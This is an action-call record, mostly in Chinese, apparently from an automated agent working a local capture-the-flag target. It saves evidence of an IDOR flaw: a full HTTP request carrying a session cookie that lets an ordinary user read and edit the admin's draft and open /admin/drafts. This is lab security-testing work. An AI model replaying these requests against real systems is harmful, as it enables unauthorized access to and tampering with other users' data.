# Action Call Record

## Action

- Name: save_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"save_evidence","evidence_content":"IDOR 管理员草稿可见性（本任务 attempt=11 一手 HTTP 交换，flag_retrieval 契约证据 idor_admin_draft_visible）。\n\n请求：\nGET /edit_draft/1 HTTP/1.1\nHost: 127.0.0.1:5003\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\nCookie: session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_2aU7w87yjB-.axTwYw.2VfkHzjeYMYaNU6dw1Ss4_Gc-JA\n\n响应：\nHTTP/1.1 200 OK\nServer: Werkzeug/3.0.6 Python/3.8.17\nDate: Mon, 14 Dec 2026 05:35:35 GMT\nContent-Type: text/html; charset=utf-8\nVary: Cookie\nConnection: close\nContent-Length: 1870\n\n正文关键片段：\n\u003ctitle\u003eEdit Draft\u003c/title\u003e\n\u003cform method=\"POST\" action=\"/edit_draft/1\"\u003e\n\u003cinput class=\"form-control form-control-lg\" id=\"title\" maxlength=\"100\" minlength=\"1\" name=\"title\" required type=\"text\" value=\"admin_draft\"\u003e\n\u003ctextarea class=\"form-control form-control-lg\" id=\"content\" name=\"content\" required\u003e\nx\u003c/textarea\u003e\n\n同时 GET /admin/drafts（同一普通账号会话）→ HTTP/1.1 200 OK，Content-Length: 1370，\u003ctitle\u003eadmin's Drafts\u003c/title\u003e，\u003ch3\u003eadmin_draft\u003c/h3\u003e \u003ca href=\"/edit_draft/1\" class=\"btn btn-primary\"\u003eView and Edit\u003c/a\u003e。\n\n控制含义：普通账号 raideruser01 携带自身会话即可读取并编辑 admin（_user_id=1）的草稿 ID=1，服务端无对象级属主校验 → 水平 IDOR 成立；/admin/drafts 对普通账号返回 200 → 垂直越权成立。该 admin_draft 正文在存储层为空（写入 x 后读回为 x，恢复后为空），flag 不在其中。","evidence_id":"idor_admin_draft_visible","identifier":"save_idor_admin_draft_visible","tool_call_id":"item_id:1927","tool_name":"do_http_request"}
```

